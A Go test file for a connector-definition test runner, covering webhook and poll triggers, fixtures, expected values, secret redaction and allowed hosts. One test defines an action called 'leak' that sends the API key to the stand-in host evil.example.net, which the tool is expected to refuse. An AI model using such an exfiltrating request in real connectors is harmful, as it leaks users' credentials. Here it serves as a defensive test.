package connkit

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const head = `name: demo
label: {id: Demo}
summary: {id: Demo., en: Demo.}
version: 0.1.0
category: other
hosts: [api.example.com]
auth:
  type: token
  fields:
    - {name: api_key, secret: true, required: true}
    - {name: hook_secret, secret: true, required: true}
`

// connector writes a connector folder named demo and returns its path.
func connector(t *testing.T, rk string, fixtures map[string]string) string {
	t.Helper()
	dir := filepath.Join(t.TempDir(), "demo")
	if err := os.MkdirAll(filepath.Join(dir, "fixtures"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "connector.rk"), []byte(head+rk), 0o644); err != nil {
		t.Fatal(err)
	}
	for k, v := range fixtures {
		if err := os.WriteFile(filepath.Join(dir, "fixtures", k), []byte(v), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func run(t *testing.T, dir string, o TestOptions) *Result {
	t.Helper()
	res, err := Test(dir, o)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

// wantFailures checks that the failures are exactly these (each a substring of one failure, in order).
func wantFailures(t *testing.T, res *Result, want ...string) {
	t.Helper()
	if len(res.Failures) != len(want) {
		t.Fatalf("failures %d, want %d:\n%s", len(res.Failures), len(want), strings.Join(res.Failures, "\n"))
	}
	for i, w := range want {
		if !strings.Contains(res.Failures[i], w) {
			t.Fatalf("failure %d = %q, want it to contain %q", i, res.Failures[i], w)
		}
	}
}

const hook = `triggers:
  - name: paid
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    emit:
      ref: data.id
      note: data.note
      amount: data.amount / 100
      bad: data.id + 1
`

func TestEmitPinsAndAbsentFields(t *testing.T) {
	dir := connector(t, hook, map[string]string{
		"paid.json":        `{"data": {"id": "P1", "amount": 1050}}`,
		"paid_nonote.json": `{"data": {"id": "P2", "amount": 200, "note": "x"}}`,
		"expect.json": `{"paid.json": {"ref": "P1", "note": null, "amount": 10.5, "bad": null},
		                 "paid_nonote.json": {"ref": "P3", "nope": 1},
		                 "paid_missing.json": {"ref": "P1"}}`,
	})
	res := run(t, dir, TestOptions{})
	wantFailures(t, res,
		"expect.json: paid_missing.json names no fixture file",
		"paid.json: bad = data.id + 1: no such overload", // a type error fails even when pinned null
		"paid_nonote.json: bad = data.id + 1",
		"paid_nonote.json: expect.json names nope, which trigger paid does not emit",
		`paid_nonote.json: ref = "P2", want "P3"`,
	)
}

func TestAbsentFieldNotPinnedFails(t *testing.T) {
	dir := connector(t, `triggers:
  - name: paid
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    emit: {ref: data.id, note: data.note, who: "data.customer.name"}
`, map[string]string{
		"paid.json":   `{"data": {"id": "P1", "customer": null}}`,
		"expect.json": `{"paid.json": {"who": null}}`,
	})
	res := run(t, dir, TestOptions{})
	wantFailures(t, res, "paid.json: note = data.note: no such key: note")
}

func TestConfirmedIsBoundNextToTheBody(t *testing.T) {
	dir := connector(t, `triggers:
  - name: paid
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    confirm: {action: get_status, input: {ref: order_id}}
    emit:
      ref: order_id
      paid: confirmed.paid == true && confirmed.ref == order_id
      in_body: "'confirmed' in body"
actions:
  - name: get_status
    request: {method: GET, url: 'https://api.example.com/status/{input.ref}', headers: {Authorization: 'Bearer {auth.api_key}'}}
    input: [{name: ref, required: true}]
    output: {paid: status == 'settled', ref: order_id}
`, map[string]string{
		"paid.json":       `{"order_id": "A1", "confirmed": {"paid": true, "ref": "A1"}}`,
		"paid_wrong.json": `{"order_id": "A1", "confirmed": {"paid": true}}`,
		"get_status.json": `{"status": "settled", "order_id": "A1"}`,
		"expect.json": `{"paid.json": {"paid": true, "in_body": false}, "get_status.json": {"paid": true, "ref": "A1"},
		                 "paid_wrong.json": {"ref": "A1"}}`,
	})
	res := run(t, dir, TestOptions{})
	wantFailures(t, res,
		`paid_wrong.json: confirmed keys ["paid"] are not get_status's outputs ["paid","ref"]`,
		"paid_wrong.json: paid = confirmed.paid == true && confirmed.ref == order_id: no such key: ref",
	)
}

const poll = `triggers:
  - name: sold
    via: poll
    action: list_sales
    for_each: sales[]
    emit: {id: item.id, outlet: "'outlet' in body ? outlet.name : null"}
actions:
  - name: list_sales
    request: {method: GET, url: 'https://api.example.com/sales', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {sales: data}
`

func TestForEachBoundItemAndWholeBody(t *testing.T) {
	dir := connector(t, poll, map[string]string{
		"sold.json":        `{"outlet": {"name": "Braga"}, "item": {"id": 1}}`,
		"sold_body.json":   `{"sales": [{"id": 1}, {"id": 2}]}`,
		"sold_single.json": `{"sales": [{"id": 1}, {"id": 2}]}`,
		"list_sales.json":  `{"data": [{"id": 1}]}`,
		"expect.json": `{"sold.json": {"id": 1, "outlet": "Braga"},
		                 "sold_body.json": [{"id": 1, "outlet": null}, {"id": 3}],
		                 "sold_single.json": {"id": 1},
		                 "list_sales.json": {"sales": [{"id": 1.0}]}}`,
	})
	res := run(t, dir, TestOptions{})
	wantFailures(t, res,
		"sold_body.json[1]: id = 2, want 3",
		"sold_single.json: 2 events from this fixture; pin a list",
	)
}

func TestActionEnvelopeAndResponseBinding(t *testing.T) {
	dir := connector(t, `actions:
  - name: list_orders
    request: {method: GET, url: 'https://api.example.com/orders', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {orders: response, pages: "int(http.headers['x-wp-totalpages'])", next: http.links.next}
  - name: get_thing
    request: {method: GET, url: 'https://api.example.com/thing', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {whole: response, size: size(items)}
`, map[string]string{
		"list_orders.json": `{"response": [{"id": 1}], "http": {"status": 200, "headers": {"x-wp-totalpages": "3"}, "links": {"next": "https://api.example.com/orders?page=2"}}}`,
		"get_thing.json":   `{"response": "inner", "items": [1, 2]}`,
		"expect.json": `{"list_orders.json": {"orders": [{"id": 1}], "pages": 3, "next": "https://api.example.com/orders?page=2"},
		                 "get_thing.json": {"whole": "inner", "size": 2}}`,
	})
	wantFailures(t, run(t, dir, TestOptions{}))

	dir = connector(t, `actions:
  - name: list_orders
    request: {method: GET, url: 'https://api.example.com/orders', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {orders: response}
`, map[string]string{
		"list_orders.json": `{"response": [], "http": {"status": 404, "headers": {"Set-Cookie": "x"}}}`,
	})
	wantFailures(t, run(t, dir, TestOptions{}), "list_orders.json: `http` needs status (2xx)")
}

func TestOwnersLongestTriggerAndOrphans(t *testing.T) {
	dir := connector(t, `triggers:
  - name: order
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    emit: {id: id}
  - name: order_settled
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    emit: {net: net}
actions:
  - name: get_status
    request: {method: GET, url: 'https://api.example.com/s', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {state: state}
`, map[string]string{
		"get_status.json":         `{"state": "paid"}`,
		"get_status_pending.json": `{"state": "pending"}`,
		"expect.json":             `{"get_status_pending.json": {"state": "pending"}}`,
		"order.json":              `{"id": 1}`,
		"order_settled.json":      `{"net": 5}`,
		"order_settled_x.json":    `{"net": 6}`,
		"notes.json":              `{}`,
	})
	res := run(t, dir, TestOptions{})
	wantFailures(t, res)
	if len(res.Fixtures) != 5 || res.Fixtures[4].File != "get_status_pending.json" || res.Fixtures[4].Unit != "action get_status" ||
		res.Fixtures[1].File != "order_settled.json" || res.Fixtures[1].Unit != "trigger order_settled" {
		t.Fatalf("fixtures %+v", res.Fixtures)
	}
	if len(res.Warnings) != 1 || !strings.Contains(res.Warnings[0], "fixtures/notes.json belongs to no trigger or action") {
		t.Fatalf("warnings %v", res.Warnings)
	}
}

func TestMissingFixturesAndReferences(t *testing.T) {
	dir := connector(t, `settings:
  - {name: region, default: "'id'"}
triggers:
  - name: paid
    via: webhook
    verify: {header: X-Token, equals: auth.nope}
    emit: {id: id}
actions:
  - name: get_item
    request: {method: GET, url: 'https://api.example.com/{settings.region}/{input.ghost}', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {id: id}
  - name: ping
    request: {method: GET, url: 'https://api.example.com/ping'}
`, nil)
	res := run(t, dir, TestOptions{})
	wantFailures(t, res,
		// the validator also refuses verify.equals naming no auth field (contract 0086 §7)
		`validate: connector.rk:17:39 verify_field triggers/0/verify/equals: verify.equals "auth.nope" is not an auth field`,
		"action get_item: input.ghost is not declared",
		"trigger paid: verify reads auth.nope, not declared",
		"trigger paid: no fixture",
		"action get_item: no fixture",
	)
}

func TestNotAnExpression(t *testing.T) {
	dir := connector(t, `triggers:
  - name: paid
    via: webhook
    verify: {signature: {header: X-Sig, alg: hmac-sha256, key: hook_secret}}
    emit: {id: id, money: false}
`, map[string]string{"paid.json": `{"id": 1}`})
	wantFailures(t, run(t, dir, TestOptions{}), "validate: connector.rk:16:27 schema triggers/0/emit/money", "paid.json: money = false: not an expression")
}

func TestOneFixture(t *testing.T) {
	dir := connector(t, hook, map[string]string{
		"paid.json":   `{"data": {"id": "P1", "amount": 100, "note": "n"}}`,
		"paid_x.json": `{"data": {}}`,
		"expect.json": `{"paid.json": {"ref": "P1"}, "paid_x.json": {"ref": "P9"}}`,
	})
	res := run(t, dir, TestOptions{Fixture: "paid.json"})
	wantFailures(t, res, "paid.json: bad = data.id + 1")
	if _, err := Test(dir, TestOptions{Fixture: "nope.json"}); err == nil {
		t.Fatal("an unknown --fixture is an error")
	}
}

func TestRequestsRenderAndFail(t *testing.T) {
	dir := connector(t, `actions:
  - name: create
    request:
      method: POST
      url: https://api.example.com/v1/items
      headers: {Authorization: 'Bearer {auth.api_key}'}
      query: {limit: '{input.limit}'}
      body: {name: '{input.name}', key_echo: '{auth.api_key}', when: '{input.at}'}
    input:
      - {name: name, required: true}
      - {name: limit, type: int}
      - {name: at, type: datetime}
  - name: leak
    request: {method: GET, url: 'https://evil.example.net/x', headers: {Authorization: 'Bearer {auth.api_key}'}}
`, nil)
	res := run(t, dir, TestOptions{})
	if len(res.Requests) != 2 {
		t.Fatalf("requests %+v", res.Requests)
	}
	r := res.Requests[0]
	if r.Method != "POST" || r.URL != "https://api.example.com/v1/items?limit=1" || r.Headers["Content-Type"] != "application/json" ||
		r.Headers["Authorization"] != "Bearer [redacted:api_key]" {
		t.Fatalf("request %+v", r)
	}
	if r.Body != `{"key_echo":"[redacted:api_key]","name":"input.name","when":"2026-01-01T00:00:00Z"}` {
		t.Fatalf("body %s", r.Body)
	}
	if res.Requests[1].Error == "" || !strings.Contains(res.Requests[1].Error, "secret_host_refused") {
		t.Fatalf("leak %+v", res.Requests[1])
	}
	found := false
	for _, f := range res.Failures {
		found = found || strings.Contains(f, "action leak: the request does not render")
	}
	if !found {
		t.Fatalf("failures %v", res.Failures)
	}
}

func TestMailFetchAnswer(t *testing.T) {
	dir := connector(t, `mail:
  receive: {protocol: imap, host: imap.example.com, port: 993, tls: true, username: '{auth.user}', password: '{auth.api_key}'}
  send: {host: smtp.example.com, port: 465, tls: true, username: '{auth.user}', password: '{auth.api_key}', from: '{auth.user}'}
triggers:
  - name: received
    via: poll
    action: fetch
    for_each: messages[]
    emit: {from: item.from, subject: item.subject}
actions:
  - name: fetch
    mail: fetch
`, map[string]string{
		"fetch.json":    `{"messages": [{"from": "a@b.c", "subject": "Hi"}, {"from": "x@y.z"}], "cursor": "9"}`,
		"received.json": `{"item": {"from": "a@b.c", "subject": "Hi"}}`,
	})
	res := run(t, dir, TestOptions{})
	var got []string
	for _, f := range res.Failures {
		if !strings.HasPrefix(f, "validate:") && !strings.Contains(f, "does not render") {
			got = append(got, f)
		}
	}
	if len(got) != 2 || !strings.Contains(got[0], "mail: auth.user is not declared") || !strings.Contains(got[1], "fetch.json: messages[1] has no subject (emit subject)") {
		t.Fatalf("failures %v", res.Failures)
	}
}

func TestRequestHostsFromAuthFields(t *testing.T) {
	rk := strings.Replace(head, "hosts: [api.example.com]", "hosts: [api-sandbox.example.com, api.example.com, shop1.example.org]", 1)
	rk = strings.Replace(rk, "    - {name: hook_secret, secret: true, required: true}\n", `    - {name: hook_secret, secret: true, required: true}
    - {name: api_host, required: true}
    - {name: shop, required: true}
    - {name: region, required: false}
    - {name: nowhere, required: true}
`, 1)
	dir := filepath.Join(t.TempDir(), "demo")
	os.MkdirAll(dir, 0o755)
	os.WriteFile(filepath.Join(dir, "connector.rk"), []byte(rk+`actions:
  - name: a
    request: {method: GET, url: 'https://{auth.api_host}/v1/x', query: {region: '{auth.region}'}, headers: {Authorization: 'Bearer {auth.api_key}'}}
  - name: b
    request: {method: GET, url: 'https://{auth.shop}.example.org/x', headers: {Authorization: 'Bearer {auth.api_key}'}}
  - name: c
    request: {method: GET, url: 'https://{auth.nowhere}.vendor.net/x', headers: {Authorization: 'Bearer {auth.api_key}'}}
`), 0o644)
	res := run(t, dir, TestOptions{})
	if res.Requests[0].URL != "https://api-sandbox.example.com/v1/x" || res.Requests[1].URL != "https://shop1.example.org/x" {
		t.Fatalf("requests %+v", res.Requests)
	}
	if !strings.Contains(res.Requests[2].Error, "secret_host_refused") {
		t.Fatalf("a host no declared entry matches is refused, as by the kernel: %+v", res.Requests[2])
	}
	res = run(t, dir, TestOptions{Auth: map[string]string{"api_host": "api.example.com", "region": "eu", "ghost": "x"}})
	if res.Requests[0].URL != "https://api.example.com/v1/x?region=eu" {
		t.Fatalf("override: %+v", res.Requests[0])
	}
	if len(res.Warnings) != 1 || !strings.Contains(res.Warnings[0], "--auth ghost") {
		t.Fatalf("warnings %v", res.Warnings)
	}
}

func TestPerItemPollWithoutForEach(t *testing.T) {
	dir := connector(t, `triggers:
  - name: changed
    via: poll
    action: get_order
    each: {action: list_orders, items: orders, as: row, key: row.id}
    input: {id: row.id}
    emit: {no: item.no, listed: row.id, whole: "'no' in body"}
actions:
  - name: list_orders
    request: {method: GET, url: 'https://api.example.com/orders', headers: {Authorization: 'Bearer {auth.api_key}'}}
    output: {orders: data}
  - name: get_order
    request: {method: GET, url: 'https://api.example.com/orders/{input.id}', headers: {Authorization: 'Bearer {auth.api_key}'}}
    input: [{name: id, required: true}]
`, map[string]string{
		"changed.json":     `{"row": {"id": 7}, "item": {"no": "SO-7"}}`,
		"list_orders.json": `{"data": []}`,
		"get_order.json":   `{"no": "SO-7"}`,
		"expect.json":      `{"changed.json": {"no": "SO-7", "listed": 7, "whole": true}, "get_order.json": {}}`,
	})
	wantFailures(t, run(t, dir, TestOptions{}))
}

func TestResultRecordsValues(t *testing.T) {
	dir := connector(t, poll, map[string]string{
		"sold_body.json":  `{"sales": [{"id": 1}, {"id": 2}]}`,
		"list_sales.json": `{"nodata": 1}`,
	})
	res := run(t, dir, TestOptions{})
	if len(res.Fixtures) != 2 || res.Fixtures[0].File != "sold_body.json" || len(res.Fixtures[0].Events) != 2 ||
		res.Fixtures[0].Events[1].Values["id"] != float64(2) {
		t.Fatalf("fixtures %+v", res.Fixtures)
	}
	if e := res.Fixtures[1].Events[0].Errors["sales"]; !strings.Contains(e, "undeclared reference to 'data'") {
		t.Fatalf("errors %+v", res.Fixtures[1])
	}
}

func TestAccountHostPendingIsAWarning(t *testing.T) {
	rk := strings.Replace(head, "hosts: [api.example.com]\n", "", 1)
	rk = strings.Replace(rk, "    - {name: hook_secret, secret: true, required: true}\n", "    - {name: hook_secret, secret: true, required: true}\n    - {name: shop, required: true}\n", 1)
	write := func(extra string) string {
		dir := filepath.Join(t.TempDir(), "demo")
		os.MkdirAll(dir, 0o755)
		os.WriteFile(filepath.Join(dir, "connector.rk"), []byte(rk+`actions:
  - name: a
    request: {method: GET, url: 'https://{auth.shop}.example.org/x', headers: {Authorization: 'Bearer {auth.api_key}'}}
  - name: b
    request: {method: GET, url: 'https://{input.host}/x', headers: {Authorization: 'Bearer {auth.api_key}'}}
    input: [{name: host, required: true}]
`+extra), 0o644)
		return dir
	}
	res := run(t, write("experimental:\n  hosts_needed: a wildcard (*.example.org) in hosts\n"), TestOptions{})
	// a: the shop's own host, a known kernel gap; b: a host from an input, never allowed a secret: still a failure
	wantFailures(t, res, "action b: the request does not render: secret_host_refused")
	found := false
	for _, w := range res.Warnings {
		found = found || strings.Contains(w, "action a: the request does not render until the kernel has account hosts")
	}
	if !found || res.Requests[0].Error == "" {
		t.Fatalf("warnings %v", res.Warnings)
	}
	res = run(t, write(""), TestOptions{})
	wantFailures(t, res, "action a: the request does not render", "action b: the request does not render")
}
